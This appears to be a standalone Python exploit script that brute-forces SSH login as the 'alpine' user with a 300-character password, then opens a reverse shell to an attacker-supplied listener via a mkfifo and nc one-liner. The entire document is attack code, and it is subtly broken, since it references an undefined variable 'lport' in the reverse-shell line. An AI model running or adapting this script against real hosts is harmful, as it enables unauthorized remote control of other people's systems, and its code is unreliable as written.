#!/usr/bin/env python3

import paramiko
import sys
import time

host = sys.argv[1]
lhost = sys.argv[2]
port = int(sys.argv[3]) if len(sys.argv) > 3 else 4444

pw = "A" *300

t = paramiko.Transport((host, 22))

t.start_client(timeout=10)
for i in range(1, 7):
        try:
           t.auth_passwd("alpine" , pw )
           print(f"[*] attempt {i}:  authticated")
           break
        except:
           print(f"[-] attempt {i}: denied")

if not t.is_authenticated():
        print("[-]failed")
        sys.exit()

rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch= t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
